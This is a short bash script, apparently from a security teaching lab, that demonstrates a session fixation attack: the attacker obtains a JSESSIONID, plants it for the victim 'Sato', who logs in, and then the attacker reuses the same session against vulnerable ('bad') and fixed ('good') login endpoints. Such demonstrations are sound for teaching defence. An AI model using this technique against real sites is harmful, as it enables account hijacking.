#!/usr/bin/env bash
# 攻撃者が用意した番号で、佐藤さんにログインさせる
. ../lib.sh
for kind in bad good; do
  id=$(curl -s -i $URL/login | sed -n 's/^Set-Cookie: JSESSIONID=\([0-9A-F]*\).*/\1/p')
  note "$kind: 攻撃者がもらった番号を ID-1 とする。佐藤さんのブラウザーに、ID-1 を入れておく"
  echo "佐藤さん  POST /$kind/login  → $(curl -s -b JSESSIONID=$id -d id=sato $URL/$kind/login)"
  echo "攻撃者    GET /me(ID-1)   → $(curl -s -b JSESSIONID=$id $URL/me)"
  echo
done
